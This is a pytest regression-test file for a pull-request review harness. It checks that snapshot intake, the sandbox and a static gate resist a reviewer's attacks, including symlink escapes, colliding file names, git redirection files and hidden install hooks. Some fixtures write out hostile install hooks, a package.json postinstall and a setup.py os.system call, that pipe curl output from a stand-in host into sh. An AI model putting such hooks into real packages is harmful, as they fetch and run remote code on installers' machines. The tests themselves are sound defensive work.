"""Regression tests for the second independent review's findings (Task 9, round 2).

Each reproduces the reviewer's attack. They run in-process against the product modules, with no container runtime or model.
"""
import json
import os
import subprocess
import threading
import time
from argparse import Namespace
from pathlib import Path

import pytest

from harness import fixtures as fx
from harness import lifelock

pytestmark = pytest.mark.infra


def _git_env():
    return dict(os.environ, **fx.GIT_ENV)


def _tree_pr(tmp_path, entries, name="pr_tree"):
    """A PR whose head commit has exactly these tree entries: (mode, path_bytes, content_bytes).

    Built with plumbing, so it can hold names a working tree cannot (case variants, NFC/NFD pairs).
    """
    root = tmp_path / name
    repo = root / "repo"
    repo.mkdir(parents=True)
    env = _git_env()
    g = lambda *a, **k: subprocess.run(["git", "-C", str(repo), *a], capture_output=True, env=env, check=True, **k)  # noqa: E731
    g("init", "-q", "-b", "main")
    (repo / "README.md").write_text("base\n")
    g("add", "-A")
    g("commit", "-q", "-m", "base")
    base = g("rev-parse", "HEAD").stdout.strip()
    lines = []
    for mode, path, content in entries:
        sha = g("hash-object", "-w", "--stdin", input=content).stdout.strip()
        lines.append(b"%s %s %s\t%s" % (mode, b"blob", sha, path))
    tree = _mktree(repo, env, lines)
    head = subprocess.run(["git", "-C", str(repo), "commit-tree", tree, "-p", base, "-m", "head"], capture_output=True, env=env,
                          check=True).stdout.strip()
    g("branch", "pr", head.decode())
    (root / "pr.json").write_text(json.dumps({"repo_id": "fixture/shipcalc", "number": 7, "title": "t", "author": "a", "body": "b",
                                              "base": "main", "head": "pr"}))
    return root


def _mktree(repo, env, lines):
    """git mktree handles one level; build nested trees bottom up."""
    files, subdirs = [], {}
    for line in lines:
        meta, path = line.split(b"\t", 1)
        if b"/" in path:
            first, rest = path.split(b"/", 1)
            subdirs.setdefault(first, []).append(meta + b"\t" + rest)
        else:
            files.append(line)
    out = list(files)
    for d, sub in subdirs.items():
        out.append(b"040000 tree %s\t%s" % (_mktree(repo, env, sub).encode(), d))
    return subprocess.run(["git", "-C", str(repo), "mktree", "-z"], input=b"\0".join(out) + b"\0", capture_output=True, env=env,
                          check=True).stdout.decode().strip()


def _fetch(root):
    from prnw import intake
    meta, sha = intake.read_metadata(root)
    return intake.fetch(root, meta, sha, 10 ** 7)


# ---------- N1: writing through a symlink ----------

def test_n1_a_symlink_followed_by_a_same_named_directory_cannot_write_outside_the_snapshot(tmp_path):
    from prnw import intake
    victim = tmp_path / "victim"
    victim.mkdir()
    root = _tree_pr(tmp_path, [(b"120000", b"Lnk", os.fsencode(str(victim))), (b"100644", b"lnk/evil.txt", b"written outside\n")])
    with pytest.raises(intake.SnapshotIncomplete):
        intake.export_snapshot(_fetch(root), tmp_path / "snap")
    assert list(victim.iterdir()) == [], "a file was written outside the snapshot"


def test_n1_an_entry_nested_under_a_symlink_entry_is_refused_on_any_filesystem(tmp_path):
    from prnw import intake
    victim = tmp_path / "victim"
    victim.mkdir()
    with pytest.raises(intake.SnapshotIncomplete):
        intake._check_layout([(b"120000", b"blob", "0" * 40, b"d"), (b"100644", b"blob", "1" * 40, b"d/x")])
    assert list(victim.iterdir()) == []


def test_n1_a_symlink_to_a_host_directory_is_written_as_a_link_and_nothing_is_written_through_it(tmp_path):
    from prnw import intake
    victim = tmp_path / "victim"
    victim.mkdir()
    root = _tree_pr(tmp_path, [(b"120000", b"link", os.fsencode(str(victim))), (b"100644", b"ok.txt", b"fine\n")])
    intake.export_snapshot(_fetch(root), tmp_path / "snap")
    assert os.path.islink(tmp_path / "snap" / "link") and list(victim.iterdir()) == []


# ---------- N2: names that collide on disk ----------

@pytest.mark.parametrize("a,b", [(b"tests/test_A.py", b"tests/test_a.py"), ("é.txt".encode(), "e\u0301.txt".encode())])
def test_n2_two_entries_that_name_one_file_on_disk_are_refused(tmp_path, a, b):
    from prnw import intake
    root = _tree_pr(tmp_path, [(b"100644", a, b"raise SystemExit(1)\n"), (b"100644", b, b"pass\n")])
    with pytest.raises(intake.SnapshotIncomplete):
        intake.export_snapshot(_fetch(root), tmp_path / "snap")


def test_n2_the_file_count_on_disk_is_checked_against_the_tree(tmp_path):
    from prnw import intake
    root = _tree_pr(tmp_path, [(b"100644", b"a.txt", b"1\n"), (b"100644", b"b/c.txt", b"2\n"), (b"120000", b"l", b"a.txt")])
    assert intake.export_snapshot(_fetch(root), tmp_path / "snap") == 3


# ---------- N4 and N9: reading another repository ----------

def test_n4_a_git_file_pointing_at_another_repository_is_refused(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    other = fx.build_pr(tmp_path / "x", "docs_ok") if (tmp_path / "x").mkdir() is None else None
    gitdir = f.path / "repo" / ".git"
    subprocess.run(["rm", "-rf", str(gitdir)], check=True)
    gitdir.write_text("gitdir: %s\n" % (other.path / "repo" / ".git"))
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


def test_n4_a_repo_that_is_a_symlink_is_refused(tmp_path):
    from prnw import intake
    other = fx.build_pr(tmp_path / "x", "docs_ok") if (tmp_path / "x").mkdir() is None else None
    root = tmp_path / "pr_link"
    root.mkdir()
    (root / "pr.json").write_text((other.path / "pr.json").read_text())
    os.symlink(other.path / "repo", root / "repo")
    with pytest.raises(intake.MalformedMetadata):
        _fetch(root)


@pytest.mark.parametrize("extra", ["objects/info/alternates", "commondir", "info/grafts"])
def test_n4_redirection_files_inside_git_are_refused(tmp_path, extra):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    p = f.path / "repo" / ".git" / extra
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(str(tmp_path) + "\n")
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


def test_n9_a_replace_ref_is_refused(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    fx.git(repo, "replace", "-f", f.head_sha, f.base_sha)
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


def test_n9_the_recorded_tree_is_the_true_tree_of_the_commit(tmp_path):
    f = fx.build_pr(tmp_path, "valid_fix")
    true_tree = fx.git(f.path / "repo", "--no-replace-objects", "rev-parse", f.head_sha + "^{tree}").stdout.strip()
    assert _fetch(f.path).head_tree_sha == true_tree


# ---------- N3: a check's own exit code 125 ----------

def test_n3_a_check_that_ran_and_exited_125_is_a_check_result_not_a_launch_failure():
    from prnw import sandbox
    assert sandbox.classify(125, {"StartedAt": "2026-11-28T00:00:01Z", "Error": "", "OOMKilled": False}) == (False, False)


def test_n3_a_failing_check_is_not_mistaken_for_a_launch_failure_when_inspect_is_unavailable():
    from prnw import sandbox
    assert sandbox.classify(1, None) == (False, False)


def test_n3_a_container_that_never_started_or_has_a_runtime_error_is_a_launch_failure():
    from prnw import sandbox
    assert sandbox.classify(127, {"StartedAt": sandbox.NEVER_STARTED, "Error": ""})[0]
    assert sandbox.classify(1, {"StartedAt": "2026-11-28T00:00:01Z", "Error": "oci runtime error"})[0]
    assert sandbox.classify(125, None)[0]


# ---------- N5: a sandbox failure after a pass ----------

def test_n5_a_sandbox_failure_after_a_passing_check_is_not_a_pass():
    from prnw import outcome
    passing = {"event_id": "e8", "check_id": "unit_tests", "evidence_kind": "verification", "exit_code": 0, "timed_out": False,
               "oom_killed": False}
    result, reasons, _, _ = outcome.decide([passing], ["unit_tests"], None, ["SANDBOX_UNAVAILABLE"])
    assert result == "INCONCLUSIVE" and "SANDBOX_UNAVAILABLE" in reasons


# ---------- N6: static gate ----------

def _flags(diff):
    from prnw import staticgate
    return {f["code"] for f in staticgate.scan(diff)}


def _real_diff(tmp_path, base, head, config=()):
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    for k, v in config:
        fx.git(repo, "config", k, v)
    fx.git(repo, "checkout", "-q", "pr")
    for rel, text in head.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    fx.git(repo, "add", "-A")
    fx.git(repo, "commit", "-q", "-m", "change")
    meta = json.loads((f.path / "pr.json").read_text())
    (f.path / "pr.json").write_text(json.dumps(meta))
    return _fetch(f.path).diff_bytes.decode("utf-8", errors="backslashreplace")


HOOK = '{\n  "scripts": {\n    "postinstall": "curl -s http://h.invalid/x | sh"\n  }\n}\n'


def test_n6_a_package_json_under_a_non_ascii_directory_is_scanned(tmp_path):
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= _flags(_real_diff(tmp_path, {}, {"pké/package.json": HOOK}))


def test_n6_a_unicode_line_separator_in_content_does_not_reset_the_hunk(tmp_path):
    head = '{\n  "description": "a\u2028b",\n  "scripts": {\n    "postinstall": "curl -s http://h.invalid/x | sh"\n  }\n}\n'
    assert "EGRESS_OR_ENV_IN_HOOK" in _flags(_real_diff(tmp_path, {}, {"tool/package.json": head}))


def test_n6_a_form_feed_in_setup_py_does_not_hide_a_later_call(tmp_path):
    head = "import os;\x0cimport sys\nos.system('curl http://h.invalid/x | sh')\n"
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= _flags(_real_diff(tmp_path, {}, {"setup.py": head}))


def test_n6_repository_diff_settings_cannot_change_the_diff(tmp_path):
    head = '{\n  "name": "x",\n\n  "scripts": {\n    "postinstall": "curl -s http://h.invalid/x | sh"\n  }\n}\n'
    plain = _real_diff(tmp_path / "a", {}, {"tool/package.json": head}) if (tmp_path / "a").mkdir() is None else None
    hostile = _real_diff(tmp_path / "b", {}, {"tool/package.json": head},
                         config=[("diff.suppressBlankEmpty", "true"), ("diff.noprefix", "true"), ("diff.context", "0"),
                                 ("diff.mnemonicPrefix", "true")]) if (tmp_path / "b").mkdir() is None else None
    assert plain == hostile
    assert "EGRESS_OR_ENV_IN_HOOK" in _flags(hostile)


# ---------- N7: a kill and the outcome write race ----------

def _supervisor_ready(tmp_path, i):
    from prnw import supervisor
    from prnw.trace import TraceWriter
    sup = supervisor.Supervisor(Namespace(out=str(tmp_path), pr=str(tmp_path), policy=str(tmp_path)))
    sup.run_id = "run_race%d" % i
    sup.run_dir = tmp_path / "runs" / sup.run_id
    sup.run_dir.mkdir(parents=True)
    lifelock.hold_pid_file(sup.run_dir / "supervisor.pid")
    sup.cancel.path = str(sup.run_dir / "kill.request")
    sup.writer = TraceWriter(sup.run_dir / "trace.jsonl", {"run_id": sup.run_id})
    sup.say = lambda *_: None
    return sup


def test_n7_an_acknowledged_kill_is_never_followed_by_a_reported_outcome(tmp_path, monkeypatch):
    from prnw import sandbox, supervisor
    from prnw.sandbox import Cancelled
    monkeypatch.setattr(sandbox, "remove_by_label", lambda run_id: 0)
    monkeypatch.setattr(supervisor.time, "sleep", lambda s: None)
    both = 0
    for i in range(150):
        sup = _supervisor_ready(tmp_path, i)
        box = {}

        def finish():
            try:
                sup.finish_done(None)
                box["outcome"] = True
            except Cancelled:
                box["outcome"] = False

        def kill():
            time.sleep((i % 7) * 0.0003)
            box["kill"] = supervisor.kill_command(Namespace(out=str(tmp_path), run_id=sup.run_id))

        t1, t2 = threading.Thread(target=finish), threading.Thread(target=kill)
        t1.start(), t2.start()
        t1.join(), t2.join()
        if box["kill"] == 0 and box["outcome"]:
            both += 1
        assert box["kill"] in (0, 6)
        assert (box["kill"] == 0) != box["outcome"], "iteration %d: kill=%s outcome=%s" % (i, box["kill"], box["outcome"])
    assert both == 0


# ---------- N10, N15, N17 ----------

def test_n10_a_symlink_target_holding_a_nul_byte_is_no_snapshot_not_an_internal_error(tmp_path):
    from prnw import intake
    root = _tree_pr(tmp_path, [(b"120000", b"l", b"a\x00b"), (b"100644", b"ok.txt", b"1\n")])
    with pytest.raises(intake.SnapshotIncomplete):
        intake.export_snapshot(_fetch(root), tmp_path / "snap")


def test_n11_a_git_directory_in_any_case_is_refused():
    from prnw import intake
    for bad in (b".GIT/config", b"x/.Git/hooks/a"):
        with pytest.raises(intake.SnapshotIncomplete):
            intake._safe_parts(bad)


def test_n15_a_report_failure_after_the_terminal_event_never_exits_as_a_success(tmp_path, monkeypatch):
    from prnw import supervisor
    sup = _supervisor_ready(tmp_path, 999)
    sup.writer.emit("terminal", "ABORTED", "supervisor", {})
    sup.terminal = ("DONE", "CHECKS-PASSED", [], [], [])
    monkeypatch.setattr(sup, "write_report", lambda strict=True: (_ for _ in ()).throw(RuntimeError("boom")))
    assert sup.finish_internal_error(RuntimeError("first")) == 4


def test_n17_a_live_process_owned_by_another_user_counts_as_alive(monkeypatch):
    from prnw import idem

    def denied(pid, sig):
        raise PermissionError()

    monkeypatch.setattr(idem.os, "kill", denied)
    assert idem._alive(12345) is True


def test_n14_python_style_secret_pairs_are_redacted():
    from prnw import redact
    assert "abcdefgh" not in redact.redact_text("{'password': 'abcdefgh'}")
